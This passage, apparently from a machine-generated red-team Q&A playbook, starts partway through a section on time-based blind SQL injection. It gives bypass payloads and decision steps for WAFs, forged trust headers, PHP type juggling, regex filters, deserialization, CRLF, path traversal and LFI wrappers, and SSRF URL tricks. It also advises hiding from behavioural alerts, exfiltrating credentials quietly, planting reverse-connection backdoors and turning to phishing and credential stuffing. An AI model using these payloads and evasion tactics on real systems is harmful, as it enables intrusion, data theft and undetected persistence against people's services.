**A2**: First measure the "no-injection baseline latency" and the "injected sleep(N) latency," and judge by the difference rather than the absolute value. Calibrate the baseline before judging, otherwise you will misread the server's own slowness as a successful injection.
**Q3**: What if increasing the delay triggers the WAF or request timeout?
**A3**: Find a delay window that is "distinguishable but not timing out": above the network jitter P95 and below the WAF/gateway timeout. Binary-search this window. Too large triggers protection, too small drowns in noise.
**Q4**: Time-based blind is really too unreliable and too slow. Where do I turn?
**A4**: Switch to OOB exfiltration (if outbound is available, one request carries multiple bytes, unaffected by timing noise) or find a boolean difference channel again. Time-based blind is the last resort; switch immediately once a more stable channel exists.
**Q5**: How do I reduce the total number of requests for time-based blind?
**A5**: Use conditional bitwise operations to determine one bit at a time rather than guessing characters linearly, and use heavy-weight sleeps only on the "true" branch for binary search. What you optimize is the information carried per timing probe.

### Auth Header / Internal Trust Header Forgery
**Q1**: A feature says "internal network only / admin only" and is blocked by a front-end gate. How do I bypass it?
**A1**: Try forging trust-source headers: set `X-Forwarded-For`, `X-Real-IP`, `X-Originating-IP`, `Client-IP` to `127.0.0.1`/internal ranges to fool source-IP-based access control. Many applications naively trust these forgeable headers.
**Q2**: IP headers do not work. Are there other trust headers?
**A2**: Try `X-Forwarded-Host`/`X-Original-URL`/`X-Rewrite-URL` (path override to bypass front-end ACLs), custom internal auth headers (`X-Internal`, `X-Auth`). Front-end proxies often enforce ACLs by path; use URL override headers to make the path the back end sees differ from what the proxy judged.
**Q3**: How do I discover which headers the target trusts?
**A3**: Observe how responses react to different headers (behavior changes as soon as a certain header is added), leaked default trust lists of frameworks/middleware, custom header names appearing in JS/config. Let behavior changes tell you which header is trusted.
**Q4**: Header forgery is all ineffective and access control is solidly implemented at the application layer. Where do I turn?
**A4**: Switch to the privilege escalation dimension: use a low-privilege account to access high-privilege endpoints (vertical privilege escalation), change resource IDs to access others' data (horizontal privilege escalation/IDOR), find endpoints that forgot authorization (usually new endpoints, internal endpoints, export/callback endpoints). When trust headers are sealed off, attack the omissions in authorization coverage.
**Q5**: What are the high-value targets for this kind of bypass?
**A5**: Admin backends, actuator/monitoring endpoints, internal API gateways, debug interfaces. They often assume "reachable = trusted" and neglect authorization, making them high-yield grounds for trust header forgery.

### Inferring the Target Tech Stack from "What Gets Filtered"
**Q1**: How do I exploit the information "what gets filtered" itself?
**A1**: Filter rules expose the tech stack. If it specifically blocks `union select` but ignores NoSQL syntax, the back end is likely SQL; if it blocks `{{}}`, there may be a template engine; if it blocks `../`, there is a file operation surface. Defense rules are the defender's confession of "what vulnerability surface I have."
**Q2**: How exactly do I use this inference to guide the next step?
**A2**: Choose the approach in reverse: the fact that it focuses on defending SQLi means there may really be SQL interaction here, worth digging into SQLi bypasses rather than giving up; the fact that it does not defend against some class at all (e.g., SSTI/deserialization) may be a defense blind spot, so try that class first. The distribution of defense strength = a reverse guide to attack priority, but beware of two interpretations coexisting.
**Q3**: How do I distinguish "not defending against a class = no such surface" vs. "not defending = blind spot"?
**A3**: Actively send probes to confirm the existence of the attack surface (e.g., SSTI math probes, deserialization magic bytes detection). First prove "the surface exists," then judge "the missing defense is a blind spot." Do not conclude a blind spot exists just because it was not blocked.
**Q4**: What if this inference leads me into a dead end (wrong tech stack)?
**A4**: Fall back to direct fingerprints: error messages, response headers (`X-Powered-By`, `Server`), cookie names (`PHPSESSID`/`JSESSIONID`/`csrftoken`), 404 page style, static resource paths. Use hard fingerprints to correct the soft inference made from filter rules.
**Q5**: Once the tech stack is confirmed, how do I converge the payload?
**A5**: Carry only bypass variants relevant to that stack (e.g., if confirmed PHP, use PHP-specific type juggling, loose comparison, `$_REQUEST` pollution), and discard irrelevant attempts for other stacks. Converging the search space improves efficiency.

### Weak Typing / Loose Comparison to Bypass Filter Logic
**Q1**: The filter logic uses `==`/blacklist comparison. How do I bypass it in a weakly typed language?
**A1**: Exploit type juggling: in PHP, `0e123 == 0` (scientific notation), arrays bypassing `strcmp` to return null, `in_array` in loose mode, magic hash collisions. If the filter/validation relies on loose comparison, feed it a type that makes the comparison result deviate from the developer's expectation.
**Q2**: In what scenarios should I most think of weak-typing bypass?
**A2**: Login/token validation (`if($hash == $input)`), whitelist validation (`in_array($x, $allow)`), switch judgments. Anywhere "user input participates in a loose comparison and the result decides whether to allow" is a candidate.
**Q3**: What if the target is a strongly typed language (Java/Go) and this trick fails?
**A3**: Switch to that language's equivalent quirks: Java object deserialization, `.equals` vs `==`, integer overflow; or switch to encoding/normalization inconsistencies. Weak-typing bypass is language-specific; change the language and you change the arsenal — do not force it.
**Q4**: How do I first confirm the back end is a weakly typed language?
**A4**: Look at fingerprints (`X-Powered-By: PHP`, cookies, error stacks), or send type probes: pass `param[]=x` (array) to see if it reports "array to string," pass `0e1` to see the behavior. Use one type-malformed input to probe the language's type-handling personality.
**Q5**: What should I watch for after a successful weak-typing bypass?
**A5**: Such bypasses are often extremely unstable (depending on the specific version/config). Use it the moment you get it and solidify the gains as soon as possible (grab tokens/establish a foothold); do not count on it being reliable long-term.
### Attacking the Filter Itself via Wildcards / Regex Backtracking
**Q1**: The filter uses regex — can we attack the regex itself?
**A1**: Yes. If the filter regex is poorly written (nested quantifiers, backtrackable structures), craft input that triggers catastrophic backtracking (ReDoS) to max out the filter's CPU / cause a timeout, potentially causing the filter to be skipped or the service to be denied. Criterion: whether the filter regex contains dangerous structures like `(a+)+`, `(.*)*`.
**Q2**: How do we probe whether the filter regex is fragile?
**A2**: Send boundary inputs of increasing length and observe whether response time grows exponentially. Time exploding with input length = a backtracking weak point exists. Judge by the time curve.
**Q3**: The regex isn't fragile, or attacking it is pointless — where do we turn?
**A3**: Turn to inputs that "the regex can't match but the backend still parses": regexes are often improperly anchored (missing `^$`, multiline `m` mode flaws, `.` not matching newlines). Use newline `%0a` to hide the payload outside the regex's field of view. Attacking the regex's anchoring/multiline blind spots is more practical than attacking backtracking.
**Q4**: What if the regex anchoring is rigorous too?
**A4**: Turn to inserting into the payload content that the regex ignores but the backend processes (certain comments, whitespace, control characters), creating a mismatch between "the string the regex sees" and "the string the backend uses". The core is always creating a difference in understanding of the same input between two components.
**Q5**: What are the risks of this kind of attack?
**A5**: ReDoS may drag down the service and affect availability — use cautiously within scope of authorization; prefer non-destructive "anchoring bypass" over ReDoS. If a bypass works, don't use DoS.

### Systematic fuzz Strategy Against an Unknown WAF
**Q1**: We don't know this WAF at all, and can't find public bypasses — how do we systematically find a bypass?
**A1**: Build an orthogonal variant matrix and fuzz in batches by dimension: encoding dimension (URL/double URL/Unicode/HTML) × case dimension × whitespace substitution dimension × comment insertion dimension × position dimension (query/body/header/cookie) × Content-Type dimension. Try each dimension independently, record block/pass, and find the dimension combinations with "high pass rate".
**Q2**: The variant space explodes — how do we control cost?
**A2**: Layered pruning: first try a few representatives per single dimension, eliminate dimensions that block everything, and only combine on dimensions that "have passes". Don't do the full Cartesian product from the start — first find the axes with signal, then go deeper.
**Q3**: What if fuzzing is constantly interrupted by rate limiting?
**A3**: Turn to infrastructure: slow down + rotate proxies to ensure fuzzing can finish (see rate-limit pivoting), or narrow down to the few most promising variants and hit them precisely. The premise of fuzzing is being able to keep sending requests — solve the channel first.
**Q4**: The whole variant matrix ran with not a single pass — where do we turn?
**A4**: It means this point is hard to bypass at the payload level — turn to orthogonal battlefields: change the injection point, change the vulnerability type, change Content-Type/protocol layer, bypass the whole WAF (direct-to-origin), or turn to logic flaws. If fuzzing one point to the end doesn't work, switch points — don't hang yourself on one tree.
**Q5**: After finding a passing variant, how do we maximize its use?
**A5**: Solidify it into a "bypass template" for that target, apply it to all similar injection points, and combine it with the real attack payload (first verify the carrier passes, then load the warhead). Distinguish the two-step verification of "transport layer passes" and "warhead is effective".

### Troubleshooting When the payload Passes the WAF but the Attack Doesn't Work
**Q1**: The variant successfully bypasses the WAF (no longer blocked), but the vulnerability doesn't seem to trigger — where's the problem?
**A1**: Separate the two stages of "bypass" and "exploitation". Bypass success ≠ exploitation success. It may be that the encoding/transformation used for bypass broke the payload semantics (e.g. comments inserted in the wrong place changed the SQL logic). Fall back to a "payload known to work in a no-WAF environment", apply the bypass transformations step by step, and find which step both passes the WAF and preserves semantics.
**Q2**: How do we confirm the payload itself is valid without a WAF?
**A2**: First verify the vulnerability exists and the syntax is correct on an equivalent simple injection that doesn't trigger the WAF (e.g. a pure numeric blind injection probe), then layer on the bypass. First prove "the hole really exists and my syntax is right", then solve "passing the WAF". Don't mistake a wrongly written payload for a WAF block.
**Q3**: The semantics aren't broken but it still doesn't work?
**A3**: Check the context assumptions: the injection point's quote closure, field type, whether the comment character matches the backend (`--`, `#`, `/**/`), column count, data type. Exploitation failing after a successful bypass is nine times out of ten because the injection context isn't aligned, not the WAF.
**Q4**: Repeated tuning doesn't work — suspect there's no hole at all — where do we turn?
**A4**: Turn to verifying the vulnerability's authenticity: use a clearer probe (deterministic delay of time-based blind, deterministic callback of OOB) to confirm whether the backend really executed my input. If confirmed not executed, then this point has no hole — turn to the next attack surface. Don't endlessly tune the payload on a hole-less point.
**Q5**: How do we avoid wasting time on this kind of "bypass success illusion"?
**A5**: Always maintain two baselines: one "must be blocked by the WAF" to confirm the WAF is working, and one "must work without the WAF" to confirm the payload is correct. With the two baselines bracketing it, any anomaly can be quickly attributed to the WAF or the payload.

### WAF Exemptions for Static Resources / Special Paths
**Q1**: I heard you can hide the attack in a static resource path to bypass the WAF — what's the principle?
**A1**: WAFs often configure exemptions for static resources (`.js`/`.css`/`.jpg`/`.woff`) and specific paths (health checks, static directories) to save compute. If you can make a malicious request "look like" accessing a static resource (path suffix disguise, `;.js`, `/static/../` traversal), it may fall into the exemption rule.
**Q2**: How do we disguise it as a static resource?
**A2**: Try path parameter injection (`/api/x;.js`, `/api/x?.css`), matrix parameters, PathInfo (`/api/x/foo.js`), so the WAF judges it as static by suffix while the backend processes it normally by route. Exploit the difference in understanding of "path" between the WAF and the routing framework.
**Q3**: The static exemption doesn't exist or the disguise doesn't work — are there other exemption surfaces?
**A3**: Try HTTP methods the WAF may not inspect (`OPTIONS`/`TRACE`/`PUT`/custom verbs), specific Hosts, specific internal paths. Exemption surface = the openings humans left when deploying the WAF — enumerate methods/paths/Hosts to find that opening.
**Q4**: All exemption surfaces tried with no gap — where do we turn?
**A4**: It means the WAF deployment is rigorous with no exemption blind spots — turn back to payload semantic bypass or bypass the whole layer (direct-to-origin). The exemption surface is a "deployment configuration flaw"; if there's none, go back to "rule confrontation" or "architecture bypass".
**Q5**: How do we quickly probe the exemption path?
**A5**: For a payload known to be blocked, apply it to different path suffixes/methods/prefixes and see which combination suddenly isn't blocked. Use "same payload, different shell" to batch-probe the exemption boundary.

### Special Considerations for Deserialization payloads Passing the WAF
**Q1**: We want to hit deserialization — the payload is binary/base64 — will the WAF block it? How to handle it?
**A1**: Deserialization payloads are often encoded binary blobs (Java's `rO0`, PHP's `O:`, .NET's base64). If the WAF only does keyword matching it may not understand the whole blob and let it through, but some WAFs specifically detect these magic prefixes. First probe whether it recognizes serialization signature headers.
**Q2**: If the WAF blocks the serialization signature (e.g. `rO0` after base64), what do we do?
**A2**: Transform the serialization stream: switch to a different serialization format (if the target supports multiple), make variants of the base64 (padding, line breaks, URL-safe), or gzip-compress the serialization stream before sending (many frameworks accept compressed streams, but the WAF can't see through the compression). Compression is a sharp tool for deserialization passing the WAF.
**Q3**: What if the class names/command strings in the gadget chain are recognized by the WAF?
**A3**: Switch gadget chains (different chains have different byte signatures), avoid high-risk plaintext commands in the chain (use encoding/indirect execution), or put the command deep in the payload where the WAF can't see it. The bypass space for deserialization lies in two layers: "format encoding" and "gadget selection".
**Q4**: The deserialization point is closely watched by the WAF, or RASP hooks the dangerous gadget — where do we turn?
**A4**: Turn to an exploitation chain that doesn't go through the hooked gadget (a pure SSRF/file-write gadget rather than a command-execution gadget), or turn to another entry point. RASP often hooks command execution, but has weaker coverage of "file-write/SSRF triggered by deserialization" — bypass the monitored endpoint.
**Q5**: How do we first confirm the deserialization point exists with low risk?
**A5**: Use an OOB probe gadget (only triggers DNS/HTTP callback without executing commands) to confirm the deserialization is triggered and outbound is reachable, then send the heavy payload. First confirm "the chain works and can be triggered", then deliver the high-risk gadget, to avoid exposure and waste.

### When to Give Up Bypassing the WAF and Attack Other Assets
**Q1**: We've been fighting the WAF on one point for a long time with no progress — how do we judge whether to withdraw?
**A1**: Calculate cost-effectiveness: time already invested, remaining variant space, the value if this point is broken through. If the variant matrix is basically exhausted and even taking this point only yields low-value information, withdraw. The red team's goal is to take the target, not to conquer a certain WAF — don't fall into sunk cost.
**Q2**: After withdrawing, where do we go?
**A2**: Turn to attack surface breadth: other subdomains of the same target, other ports/services, other applications, sibling sites, supply chain/third-party components, and non-Web surfaces (email, VPN, exposed management services). The WAF usually only protects the main Web entrance; edge assets often run naked.
**Q3**: How do we systematically find these "WAF-uncovered" assets?
**A3**: Subdomain enumeration, port scanning, certificate transparency, historical assets, cloud storage buckets, test/staging environments (`test.`/`dev.`/`uat.`). Test environments often have no WAF and loose configuration — a high-value target for bypassing the entire protection system.
**Q4**: What if other assets are also protected?
**A4**: Turn to "people" and "chains": social engineering surface (phishing), leaked credential reuse (credential stuffing), keys leaked in public code repositories, third-party suppliers. When the technical surface is all hard, turning to the trust chain and identity is the standard escalation path.
**Q5**: What signals indicate "shouldn't withdraw, should persist"?
**A5**: If you've already observed clear signals that the vulnerability exists (errors, timing differences, partial bypass success), it means the hole really exists and only the final bypass step is missing — worth investing more. Persist when there's evidence "the hole is really there"; withdraw when it's pure blind guessing with no signal.

### Avoiding Behavioral Alerts After a Successful Bypass
**Q1**: We've already bypassed the WAF and got injection — will pulling a lot of data next trigger alerts again?
**A1**: Yes. Besides rule matching, WAF/risk control also has behavioral baselines (request frequency, abnormal data volume, sensitive table access). Bypassing the rules doesn't mean bypassing behavioral detection. During the data-pulling stage, control the pace, disperse, and simulate normal query volume.
**Q2**: How do we quietly exfiltrate the data?
**A2**: Small batches, stretched over time, prioritize the highest-value data (credentials, keys, information that enables lateral movement) rather than dumping the whole database. Blend into normal business hours. The goal is "take what's enough and leave" rather than "maximize the dump" and trigger large-traffic alerts.
**Q3**: What if we find data pulling has already triggered alerts (response changes/starts blocking)?
**A3**: Immediately slow down or pause, switch to a precise query that "gets the most critical information in one shot" (directly read the admin credential/key table), then move to an already-established stealthier foothold. Once the alert fires, switch from "broad collection" to "precise extraction + exfiltration".
**Q4**: We want persistent access and don't want to pass the WAF every time — what do we do?
**A4**: Turn to establishing an out-of-band channel: after getting RCE, plant a backdoor that doesn't go through the Web front door (reverse connection, independent port, legitimate service tunnel), so subsequent operations bypass the entire WAF/Web monitoring. Upgrade from "passing the WAF every time" to "bypassing the Web channel itself".
**Q5**: What's the decision principle?
**A5**: Bypassing the WAF is only "getting in the door"; the real confrontation is the stealthiness after getting in. Always take "minimum exposure to get maximum value and be sustainable" as the criterion, rather than repeatedly challenging the WAF for showmanship.

### CRLF / header Injection Bypass and Exploitation
**Q1**: A parameter is reflected into the response header — can it be exploited?
**A1**: Try CRLF injection: inject `%0d%0a` newline characters; if unfiltered, you can inject new headers (`Set-Cookie`, `Location`) or even split the response body (HTTP response splitting) causing XSS/cache poisoning. Criterion: whether the input enters the response header and the newline is unfiltered.
**Q2**: What if `%0d%0a` is filtered or normalized?
**A2**: Try equivalent newline encodings: `%0a` alone, `%0d` alone, Unicode newlines (`%e5%98%8a%e5%98%8d` etc. overlong/wide bytes folded into CR/LF by some parsers), other encoded representations of `\r\n`. Newline injection often fails at encoding normalization — switching encoding variants is the main line.
**Q3**: CRLF doesn't work, but does this header reflection point have other uses?
**A3**: Turn to Host header attacks (password reset poisoning, routing bypass), cache poisoning (poisoning cacheable responses), or the reflection itself as an XSS/open redirect point. The value of the header reflection surface is more than CRLF.
**Q4**: All ineffective — where do we turn?
**A4**: Turn to other inputs that pollute downstream (see Host/trust headers), or give up the header surface and go back to body parameter injection. Header injection is a vulnerability under specific conditions; if the conditions aren't met, switch surfaces.
**Q5**: How do we judge whether the reflection went into the header rather than the body?
**A5**: Send a probe value and search the full response (including all headers) for where it appears. Only if it appears in the header area is there a CRLF surface; if only in the body, go the XSS/injection surface. Look at the landing point to decide the play.

### Bypass Decisions for Path Traversal / LFI Filtering
**Q1**: The file-read parameter filters `../` — can path traversal still be exploited?
**A1**: Yes. First distinguish whether it's "replace once" or "recursively strip". If it only replaces once, use `....//` (after stripping the middle `../`, it reassembles into `../`), `..%2f`, `..\`, nested `..././`. If it recursively strips, switch to the encoding layer (URL double encoding `%252e%252e%252f`, overlong UTF-8). The criterion is whether the filter is one-shot or looping.
**Q2**: There's a `.php`/fixed suffix appended and we can't read arbitrary files — what do we do?
**A2**: Find a way to truncate or swallow the suffix: older versions use `%00` truncation; or exploit path length truncation; or simply don't read files and use protocol wrappers (`php://filter` to read source as base64, `php://input`/`data://` for RCE, `zip://`/`phar://` to trigger deserialization). If the suffix is hard-appended, switch to the wrapper dimension.
**Q3**: There's a basedir restriction or only a specific directory prefix is allowed?
**A3**: Use a prefix-satisfying + traversal combination (`/allowed/../../etc/xxx`) so the path both starts with the whitelist prefix and traverses out; or find a symlink within the allowed directory, an upload point to land a file, a log file (log poisoning → LFI to RCE). Prefix validation often can't stop traversal after the prefix.
**Q4**: All traversal encodings are normalized and blocked — where do we turn?
**A4**: Turn to reading/execution that "doesn't rely on traversal": the classic LFI-to-RCE combinations (including session files, logs, `/proc/self/environ`, uploaded image webshells, `phar` deserialization), or switch to other file-read primitives like SSRF/XXE. Traversal being blocked doesn't mean file-read capability is blocked — switch the file-read mechanism.
**Q5**: How do we first confirm traversal actually works (rather than being silently filtered)?
**A5**: Use a file known to exist as a probe (e.g. a system file with obvious content characteristics), and compare the response difference between the "traversal payload" and "directly reading a whitelist file". Only clear content echo or a length difference counts as successful traversal — don't be misled by an empty response.
### URL Bypass for Open Redirect / SSRF Filters
**Q1**: A URL parameter enforces a domain whitelist check (to prevent SSRF/open redirect) — how do you bypass it?
**A1**: Abuse URL parsing inconsistencies: `@` confusion (`http://trusted@evil.com`), `#`/`?` truncation, subdomain spoofing (`trusted.evil.com`), backslashes (`http://trusted\@evil.com`), omitted slashes. Different URL parsing libraries disagree on "who the host actually is" — any mismatch between the validation library and the request library is a bypass opening.
**Q2**: How do you bypass IP whitelists / internal network blocks for SSRF?
**A2**: IP representation mutation: decimal/hex/octal IPs, `0`/`0.0.0.0`/`[::]`, IPv6, DNS rebinding (resolves to a public IP during validation, to an internal IP during the request), and the various aliases of `localhost`. Internal network blocks often only blacklist the literals `127.0.0.1`/`10.x` — switch the representation and you're through.
**Q3**: What if the protocol is restricted to `http/https` (and you want to read files / hit internal services)?
**A3**: If parsing is lax, try `file://`/`gopher://`/`dict://`; if strictly limited to http, use http SSRF to hit internal HTTP services (metadata endpoints, internal admin pages). When the protocol is restricted, hunt for high-value internal targets within the allowed protocols.
**Q4**: All URL mutations get normalized and blocked — where do you pivot?
**A4**: Pivot to DNS rebinding (bypasses any validation based on "resolution results," because it changes resolution after validation but before the request) or find an allowed redirect chain (an open redirect on a whitelisted domain that carries you to the internal network). When direct construction is blocked, use the "time gap" (rebinding) or "leverage" (redirect chain).
**Q5**: Once SSRF is working, where do you go?
**A5**: Prioritize probing cloud metadata services (to grab temporary credentials), internal service discovery (port scanning), and internal unauthenticated endpoints. The value of SSRF lies in the internal network depth it unlocks after the initial foothold — bypassing the validation is just the entry ticket.
